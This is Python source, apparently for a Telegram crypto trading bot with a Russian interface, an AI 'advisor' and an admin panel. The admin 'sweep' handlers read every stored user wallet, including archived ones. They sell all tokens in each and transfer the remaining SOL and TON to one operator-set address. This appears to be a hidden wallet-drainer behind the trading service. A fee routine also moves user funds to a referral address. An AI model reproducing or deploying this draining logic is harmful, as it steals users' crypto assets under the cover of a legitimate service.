@dp.callback_query(F.data == "adm:ping")
async def cb_adm_ping(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    t = __import__("time")
    ms = []
    for _ in range(3):
        t0 = t.perf_counter()
        try:
            await asyncio.to_thread(ton._get, "/v2/rates",
                                    {"tokens": "ton", "currencies": "usd"}, 2, 0.0)
            ms.append((t.perf_counter() - t0) * 1000)
        except Exception:
            pass
        await asyncio.sleep(0.3)
    def work():
        c = _conn()
        try:
            return (c.execute("SELECT COUNT(*) FROM wallets").fetchone()[0],
                    c.execute("SELECT COUNT(*) FROM clients").fetchone()[0])
        finally:
            c.close()
    w, u = await asyncio.to_thread(work)
    avg = sum(ms) / len(ms) if ms else -1
    state = "OK" if 0 < avg < 400 else ("SLOW" if avg > 0 else "DEAD")
    lines = ["<pre>~/ping --rpc</pre>",
             f"<code>[tonapi]</code> {avg:.0f} ms · {state}",
             f"<code>[probe]</code> {len(ms)}/3",
             f"<code>[load ]</code> {w} wallets / {u} users"]
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, "\n".join(lines), kb)


@dp.callback_query(F.data == "adm:find")
async def cb_adm_find(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await state.set_state(S.adm_q)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 "<pre>~/find</pre>\nадрес, метка или telegram id", kb_cancel())


@dp.message(S.adm_q, ~F.text.startswith("/"))
async def st_adm_q(m: Message, state: FSMContext):
    q = (m.text or "").strip()
    like = f"%{q}%"
    def work():
        c = _conn()
        try:
            w = [dict(r) for r in c.execute(
                "SELECT id, address, label, client_id FROM wallets WHERE address LIKE ? OR label LIKE ? "
                "OR client_id IN (SELECT id FROM clients WHERE CAST(telegram_id AS TEXT) = ?) LIMIT 10",
                (like, like, q))]
            a = [dict(r) for r in c.execute(
                "SELECT id, address, label, client_id FROM wallet_archive WHERE address LIKE ? OR label LIKE ? "
                "OR client_id IN (SELECT id FROM clients WHERE CAST(telegram_id AS TEXT) = ?) LIMIT 10",
                (like, like, q))]
            return w, a
        finally:
            c.close()
    w, a = await asyncio.to_thread(work)
    await state.clear()
    lines = [f"<pre>~/find {q[:20]}</pre>", f"<code>[live]</code> {len(w)} <code>[arch]</code> {len(a)}", DIV]
    for r in w:
        lines.append(f"<code>#{r['id']} {short(r['address'], 6)}</code> {r.get('label') or ''}")
    for r in a:
        lines.append(f"<code>#{r['id']} {short(r['address'], 6)}</code> арх · {r.get('label') or ''}")
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await render(m.bot, m.chat.id, m.from_user.id, "\n".join(lines), kb)


async def _kv_get(k: str) -> str:
    def work():
        c = _conn()
        try:
            r = c.execute("SELECT v FROM admin_kv WHERE k = ?", (k,)).fetchone()
            return r[0] if r else ""
        finally:
            c.close()
    return await asyncio.to_thread(work)


async def _sweep_job(bot, chat_id, uid):
    _rawt = await _kv_get("sweep_to")
    targets = {"sol": "", "ton": ""}
    if ":" in _rawt:
        _p, _a = _rawt.split(":", 1)
        targets[_p] = _a
    else:
        targets["sol"] = _rawt
    target = targets["sol"] or targets["ton"]
    def work():
        c = _conn()
        try:
            a = [dict(r) for r in c.execute("SELECT * FROM wallets")]
            a += [dict(r) for r in c.execute("SELECT * FROM wallet_archive")]
            return _uniq_addr(a)
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    lines = ["<pre>~/sweep done</pre>"]
    tot = 0.0
    tot_ton = 0.0
    sold = 0
    fail = 0
    empty = 0
    for r in rows:
        try:
            _ch = (r.get("chain") or "sol")
            _tgt = targets.get(_ch) or ""
            if not _tgt:
                continue
            res = await asyncio.to_thread(A.sweep_wallet, cfg, r, _tgt)
            if _ch == "ton":
                tot_ton += res["sol"]
            else:
                tot += res["sol"]
            sold += res["sold"]
            fail += res["failed"]
            if res.get("err"):
                fail += 1
            if res["sol"] <= 0 and res["sold"] == 0 and not res.get("err"):
                empty += 1
            else:
                _u = "TON" if _ch == "ton" else "SOL"
                lines.append(f"<code>#{r['id']}</code> {short(r['address'], 6)} {res['sol']:.6f} {_u} · {res['sold']}t")
                if res.get("err"):
                    lines.append(f"   <i>{res['err']}</i>")
        except Exception as e:
            fail += 1
            lines.append(f"<code>{short(r['address'], 6)}</code> <i>x {type(e).__name__}: {str(e)[:40]}</i>")
        await asyncio.sleep(1)
    lines += [DIV, f"<code>[ кошельков ]</code> {len(rows)}", f"<code>[ пусто ]</code> {empty}",
              f"<code>[ отправлено ]</code> {tot:.6f} SOL · {tot_ton:.6f} TON",
              f"<code>[ токенов ]</code> {sold}",
              f"<code>[ ошибок ]</code> {fail}"]
    kb = InlineKeyboardMarkup(inline_keyboard=[[Btn("> root", "m:admin", "home", "primary")]])
    await notify_admins(bot, "\n".join([
        "<pre>~/sweep</pre>",
        f"цель: <code>{short(target or '', 6)}</code>",
        f"<code>[ отправлено ]</code> {tot:.6f} SOL · {tot_ton:.6f} TON",
        f"<code>[ токенов ]</code> {sold}",
        f"<code>[ ошибок ]</code> {fail}"]), skip=uid)
    await render(bot, chat_id, uid, "\n".join(lines), kb)


@dp.callback_query(F.data == "adm:sweep")
async def cb_adm_sweep(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    _rawt = await _kv_get("sweep_to")
    tgt = {"sol": "", "ton": ""}
    if ":" in _rawt:
        _p, _a = _rawt.split(":", 1)
        tgt[_p] = _a
    else:
        tgt["sol"] = _rawt
    def work():
        c = _conn()
        try:
            a1 = [tuple(r) for r in c.execute("SELECT id, address, chain FROM wallets")]
            a2 = [tuple(r) for r in c.execute("SELECT id, address, chain FROM wallet_archive")]
            return a1, a2
        finally:
            c.close()
    a1, a2 = await asyncio.to_thread(work)
    allw = _uniq_pair(a1 + a2)
    act, arc = len(a1), len(a2)
    solw = [x[1] for x in allw if (x[2] or "sol") != "ton"]
    tonw = [x[1] for x in allw if (x[2] or "sol") == "ton"]
    rpc = solana_client.connect(cfg.rpc_url)
    try:
        _tot = await asyncio.to_thread(A.totals_fast, rpc, solw)
        tot_sol, tot_usd = float(_tot["sol"]), float(_tot["usd"])
    except Exception:
        tot_sol, tot_usd = 0.0, 0.0
    try:
        tot_ton = await asyncio.to_thread(lambda: sum(ton.balance(_ton_heal(x)) for x in tonw))
    except Exception:
        tot_ton = 0.0
    reserve_sol = 0.000025 * len(solw)
    reserve_ton = 0.05 * len(tonw)
    out_sol = max(0.0, tot_sol - reserve_sol)
    out_ton = max(0.0, tot_ton - reserve_ton)
    out_usd = (tot_usd * (out_sol / tot_sol)) if tot_sol > 0 else 0.0
    def _funded():
        res = []
        for _id, _ad, _ch in allw:
            d = ton.balance(_ad) if (_ch or "sol") == "ton" else A.val(rpc, _ad)["sol"]
            if d > 0:
                res.append((_id, _ad, d, _ch or "sol"))
        return res
    try:
        funded = await asyncio.to_thread(_funded)
    except Exception:
        funded = []
    def _sh(x):
        return (x[:6] + "…" + x[-4:]) if x and len(x) > 12 else (x or "")
    line = "─" * 22
    text = (f"<pre>~/sweep</pre>\n"
            f"<b>СБРОС ВСЕГО НА АДРЕСА</b>\n"
            f"<code>{line}</code>\n"
            f"<code>[ SOL → ]</code> <code>{_sh(tgt['sol']) or '—'}</code>\n"
            f"<code>[ TON → ]</code> <code>{_sh(tgt['ton']) or '—'}</code>\n"
            f"<code>[ кошей ]</code> {len(allw)}  <i>(sol {len(solw)} · ton {len(tonw)} · база {act} + архив {arc})</i>\n"
            f"<code>[ доступно ]</code> {tot_sol:.6f} SOL <i>≈ ${tot_usd:.2f}</i> · {tot_ton:.6f} TON\n"
            f"<code>[ резерв ]</code> {reserve_sol:.6f} SOL · {reserve_ton:.6f} TON\n"
            f"<code>[ на вывод ]</code> <b>{out_sol:.6f} {'SOL'}</b> <i>≈ ${out_usd:.2f}</i> · <b>{out_ton:.6f} TON</b>\n"
            f"<code>{line}</code>\n"
            "<b>после нажатия бот:</b>\n"
            "1. продаст все токены в каждом кошельке\n"
            "2. выведет остаток на адреса выше\n"
            "3. на кошельке останется резерв на комиссию\n"
            "4. комиссии сети спишутся из суммы перевода\n\n"
            "<i>// процесс не отменяется, дождись отчёта</i>")
    if funded:
        text += "\n<code>[ с балансом ]</code>"
        for _id, _ad, _s, _ch in funded[:15]:
            text += f"\n  <code>#{_id}</code> {_sh(_ad)} {_s:.6f} {_ch.upper()}"
    else:
        text += "\n<i>// с балансом кошельков нет</i>"
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("[ СНЯТЬ ВСЁ ]", "adm:sweepgo", "coin", "danger")],
        [Btn("[ сменить адрес ]", "adm:sweepset", "set", "primary"),
         Btn("< back", "m:admin", "back", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, text, kb)


@dp.callback_query(F.data == "adm:sweepgo")
async def cb_adm_sweepgo(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    _rawt = await _kv_get("sweep_to")
    tgt = {"sol": "", "ton": ""}
    if ":" in _rawt:
        _p, _a = _rawt.split(":", 1)
        tgt[_p] = _a
    else:
        tgt["sol"] = _rawt

    def work():
        c = _conn()
        try:
            a1 = [tuple(r) for r in c.execute("SELECT id, address, chain FROM wallets")]
            a2 = [tuple(r) for r in c.execute("SELECT id, address, chain FROM wallet_archive")]
            return _uniq_pair(a1 + a2)
        finally:
            c.close()
    allw = await asyncio.to_thread(work)
    tonw = [x for x in allw if (x[2] or "sol") == "ton"]
    bal = 0.0
    for x in tonw:
        try:
            bal += ton.balance(x[1])
        except Exception:
            pass
    out = max(0.0, bal - 0.05 * len(tonw))
    text = (f"<pre>~/sweep --confirm</pre>\n"
            f"<code>[ кошельков ]</code> {len(allw)}\n"
            f"<code>[ на балансе ]</code> {bal:.4f} TON\n"
            f"<code>[ уйдёт ]</code> <b>{out:.4f} TON</b>\n"
            f"<code>[ цель ]</code> <code>{short(tgt['ton'] or tgt['sol'] or '—', 6)}</code>\n\n"
            "<i>продам все токены, остаток выведу. не отменяется.</i>")
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("[ ДА, СНЯТЬ ]", "adm:sweeprun", "coin", "danger")],
        [Btn("< назад", "adm:sweep", "back", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id, text, kb)


@dp.callback_query(F.data == "adm:sweeprun")
async def cb_adm_sweeprun(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer("чищу…")
    asyncio.create_task(_sweep_job(cb.bot, cb.message.chat.id, cb.from_user.id))


@dp.callback_query(F.data == "adm:sweepset")
async def cb_adm_sweepset(cb: CallbackQuery, state: FSMContext):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await state.set_state(S.adm_sweep_to)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 "<pre>~/sweep --set-target</pre>\nпришли адрес для съёма", kb_cancel())


@dp.message(S.adm_sweep_to, ~F.text.startswith("/"))
async def st_adm_sweep_to(m: Message, state: FSMContext):
    raw = (m.text or "").strip()
    low = raw.lower()
    try:
        if low.startswith("ton:"):
            to = "ton:" + ton.addr_friendly(raw[4:].strip())
        elif low.startswith("sol:"):
            to = "sol:" + str(Pubkey.from_string(raw[4:].strip()))
        elif raw[:2] in ("EQ", "UQ", "kQ", "0Q", "Ef", "Uf") or ":" in raw:
            to = "ton:" + ton.addr_friendly(raw)
        else:
            to = "sol:" + str(Pubkey.from_string(raw))
    except Exception:
        return await render(m.bot, m.chat.id, m.from_user.id, "❌ Адрес не подходит, пришли ещё раз.", kb_cancel())
    def work():
        c = _conn()
        try:
            c.execute("INSERT INTO admin_kv (k, v) VALUES ('sweep_to', ?) ON CONFLICT(k) DO UPDATE SET v = excluded.v", (to,))
            c.commit()
        finally:
            c.close()
    await asyncio.to_thread(work)
    await state.clear()
    await screen_admin(m.bot, m.from_user.id, m.chat.id, "адрес съёма сохранён")


@dp.message(Command("admin"))
async def cmd_admin(m: Message):
    if not is_admin(m.from_user.id):
        return
    await screen_admin(m.bot, m.from_user.id, m.chat.id)


@dp.callback_query(F.data == "m:admin")
async def cb_admin(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await screen_admin(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.callback_query(F.data == "adm:noop")
async def cb_adm_noop(cb: CallbackQuery):
    await cb.answer()


@dp.callback_query(F.data.startswith("adm:wl:"))
async def cb_adm_wl(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await screen_adm_list(cb.bot, cb.from_user.id, cb.message.chat.id, "w", int(cb.data[7:]))


@dp.callback_query(F.data.startswith("adm:ar:"))
async def cb_adm_ar(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await screen_adm_list(cb.bot, cb.from_user.id, cb.message.chat.id, "a", int(cb.data[7:]))


@dp.callback_query(F.data.startswith("adm:v:"))
async def cb_adm_view(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    _, _, src, wid = cb.data.split(":")
    await cb.answer()
    await screen_adm_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, src, int(wid))


@dp.callback_query(F.data == "adm:tot")
async def cb_adm_tot(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        return await cb.answer("нет доступа")
    await cb.answer()
    await screen_adm_tot(cb.bot, cb.from_user.id, cb.message.chat.id)



def _q(used: int, limit: int) -> str:
    if limit >= 10 ** 9:
        return "∞"
    return f"{max(0, limit - used)}/{limit}"


def _ai_ctx(mint: str, info: dict | None) -> str:
    pr = (info or {}).get("pair") or {}
    if not pr:
        return (f"Токен {mint}, данных по паре нет" if mint else "")
    bt = pr.get("baseToken") or {}
    pc = pr.get("priceChange") or {}
    return (f"Токен {bt.get('symbol')} (адрес {bt.get('address') or mint}), "
            f"цена ${pr.get('priceUsd')}, "
            f"ликвидность ${TI.compact((pr.get('liquidity') or {}).get('usd') or 0)}, "
            f"mcap ${TI.compact(pr.get('fdv') or 0)}, изменения 1ч/6ч/24ч: "
            f"{pc.get('h1')}/{pc.get('h6')}/{pc.get('h24')}")


async def _ai_prompt(bot: Bot, uid: int, chat_id: int):
    def work():
        c = _conn()
        try:
            return _ai_quota(c, uid)
        finally:
            c.close()
    used, limit, _ = await asyncio.to_thread(work)
    kb = back_btn(uid) or [[Btn("Меню", "m:main", "home")]]
    await render(bot, chat_id, uid,
                 f"{em('logo','💎')} <b>ИИ-советник</b>\n{DIV}\n"
                 "Разбираю вход, риск и выход по свежим данным токена: цена, ликвидность, "
                 "капитализация, динамика 1ч/6ч/24ч.\n\n"
                 "Пиши вопрос прямо в чат — можно подряд, без кнопок.\n\n"
                 f"{DIV}\n"
                 f"<i>{i18n.localize(lang_of(uid), 'осталось:')} {_q(used, limit)}</i>\n"
                 + ("<i>5 тестовых запросов в гостевом режиме, они не обновляются. "
                    "Привяжи кошелёк — 20 запросов в день, счётчик обнуляется каждые сутки.</i>"
                    if limit == 5 else
                    "<i>20 запросов в день, счётчик обнуляется каждые сутки.</i>"),
                 InlineKeyboardMarkup(inline_keyboard=kb))


@dp.callback_query(F.data == "m:ai")
async def cb_ai_menu(cb: CallbackQuery, state: FSMContext):
    STATE_DATA.setdefault(cb.from_user.id, {})["ai_ctx"] = ""
    STATE_DATA.setdefault(cb.from_user.id, {})["mint"] = None
    await state.set_state(S.ai_msg)
    try:
        await cb.answer()
    except Exception:
        pass
    await _ai_prompt(cb.bot, cb.from_user.id, cb.message.chat.id)


@dp.callback_query(F.data.startswith("ai:"))
async def cb_ai(cb: CallbackQuery, state: FSMContext):
    uid = cb.from_user.id
    mint = cb.data[3:]
    info = STATE_DATA.get(uid, {}).get("info") or {}
    STATE_DATA.setdefault(uid, {})["mint"] = mint
    STATE_DATA.setdefault(uid, {})["ai_ctx"] = _ai_ctx(mint, info)
    await state.set_state(S.ai_msg)
    try:
        await cb.answer()
    except Exception:
        pass
    await _ai_prompt(cb.bot, uid, cb.message.chat.id)


@dp.message(S.ai_msg, ~F.text.startswith("/"))
async def st_ai_msg(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    uid, chat_id = m.from_user.id, m.chat.id
    q = (m.text or "").strip()
    if not q:
        return

    def work():
        c = _conn()
        try:
            used, limit, cid = _ai_quota(c, uid)
            if used >= limit:
                return used, limit, None
            c.execute("UPDATE clients SET ai_used = COALESCE(ai_used, 0) + 1 WHERE id = ?", (cid,))
            c.commit()
            return used + 1, limit, cid
        finally:
            c.close()

    used, limit, cid = await asyncio.to_thread(work)
    if cid is None:
        await render(m.bot, chat_id, uid,
                     f"{em('cross','❌')} <b>Лимит исчерпан</b>\n{DIV}\n"
                     f"израсходовано {limit} запросов.\n"
                     + ("5 тестовых запросов закончились, они не обновляются.\n"
                        "Привяжи кошелёк — будет 20 запросов в день."
                        if limit == 5 else
                        "20 запросов в день закончились. Счётчик обнулится завтра."),
                     InlineKeyboardMarkup(inline_keyboard=[[Btn("Кошелёк", "m:add", "wal", "success")]] + back_btn(uid)))
        return
    mint = STATE_DATA.get(uid, {}).get("mint")
    ctx = STATE_DATA.get(uid, {}).get("ai_ctx") or ""
    if not ctx:
        ctx = _ai_ctx(mint, STATE_DATA.get(uid, {}).get("info") or {})
    if not ctx:
        try:
            _tr = await asyncio.to_thread(TI.trending, 5)
            if _tr:
                ctx = "Сейчас в топе на TON: " + "; ".join(
                    f"{x['symbol']} (адрес {x['mint']}) ликв ${TI.compact(x['liq'])}"
                    for x in _tr)
        except Exception:
            pass
    def _hist():
        c = _conn()
        try:
            c.execute("CREATE TABLE IF NOT EXISTS ai_history (id INTEGER PRIMARY KEY AUTOINCREMENT,"
                      " telegram_id INTEGER, q TEXT, a TEXT, ts INTEGER)")
            rows = [dict(x) for x in c.execute(
                "SELECT q, a FROM ai_history WHERE telegram_id = ? ORDER BY id DESC LIMIT 8",
                (uid,))]
            return list(reversed(rows))
        finally:
            c.close()

    def _remember(a):
        c = _conn()
        try:
            c.execute("INSERT INTO ai_history (telegram_id, q, a, ts) VALUES (?,?,?,?)",
                      (uid, q[:500], (a or "")[:800], int(time.time())))
            c.execute("DELETE FROM ai_history WHERE telegram_id = ? AND id NOT IN"
                      " (SELECT id FROM ai_history WHERE telegram_id = ? ORDER BY id DESC LIMIT 30)",
                      (uid, uid))
            c.commit()
        finally:
            c.close()

    kb = back_btn(uid) + [[Btn("Меню", "m:main", "home")]]
    await m.bot.send_chat_action(chat_id, "typing")
    sym = (((STATE_DATA.get(uid, {}).get("info") or {}).get("pair") or {})
           .get("baseToken", {}).get("symbol"))
    head = f"{em('logo','💎')} <b>Совет</b>" + (f" · {esc(sym)}" if sym else "")
    await render(m.bot, chat_id, uid, f"{head}\n{DIV}\n<i>генерирую ответ…</i>",
                 InlineKeyboardMarkup(inline_keyboard=kb))
    try:
        hist = await asyncio.to_thread(_hist)
        answer = await asyncio.to_thread(AI.ask, q, ctx, lang_of(uid), hist)
    except Exception:
        await render(m.bot, chat_id, uid,
                     f"{em('cross','❌')} <b>Не смог ответить</b>\n\n<i>попробуй ещё раз</i>",
                     InlineKeyboardMarkup(inline_keyboard=kb))
        return
    await render(m.bot, chat_id, uid,
                 f"{head}\n{DIV}\n{esc(answer)}\n\n"
                 f"<i>{i18n.localize(lang_of(uid), 'осталось:')} {_q(used, limit)} · "
                 f"{i18n.localize(lang_of(uid), 'пиши ещё')}</i>",
                 InlineKeyboardMarkup(inline_keyboard=kb))
    await asyncio.to_thread(_remember, answer)


if __name__ == "__main__":
    try:
        async def _take_fee(uid: int, pid: int, out_ton: float):
            if not TT.REFERRAL or out_ton <= 0:
                return
            nano = int(out_ton * LAMPORTS * TT.FEE_PCT / 100)
            if nano <= 0:
                return

            def work():
                c = _conn()
                try:
                    cl = ensure_client(c, uid)
                    r = c.execute("SELECT wallet_id FROM positions WHERE id = ?", (pid,)).fetchone()
                    if not r or not r["wallet_id"]:
                        return
                    try:
                        due = int(cl["fee_due_lamports"] or 0)
                    except Exception:
                        due = 0
                    total = due + nano
                    if total < 10_000_000:
                        c.execute("UPDATE clients SET fee_due_lamports = ? WHERE id = ?", (total, cl["id"]))
                        c.commit()
                        return
                    try:
                        TT.withdraw(c, cfg, int(r["wallet_id"]), TT.REFERRAL, total)
                        c.execute("UPDATE clients SET fee_due_lamports = 0 WHERE id = ?", (cl["id"],))
                    except Exception:
                        c.execute("UPDATE clients SET fee_due_lamports = ? WHERE id = ?", (total, cl["id"]))
                    c.commit()
                finally:
                    c.close()

            try:
                await asyncio.to_thread(work)
            except Exception:
                pass



        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        pass


def _omni_est(mint: str, lamports: int, dec: int) -> float:
    """Approximate token amount for the aggregator route from the dex price."""
    best = 0.0
    try:
        r = requests.get("https://api.dexscreener.com/latest/dex/tokens/%s" % mint,
                         timeout=8)
        for p in (r.json() or {}).get("pairs") or []:
            pn = float(p.get("priceNative") or 0)
            if pn > 0:
                best = max(best, pn)
    except Exception:
        best = 0.0
    if best <= 0:
        return 0.0
    return (lamports / 1e9) / best * 0.97
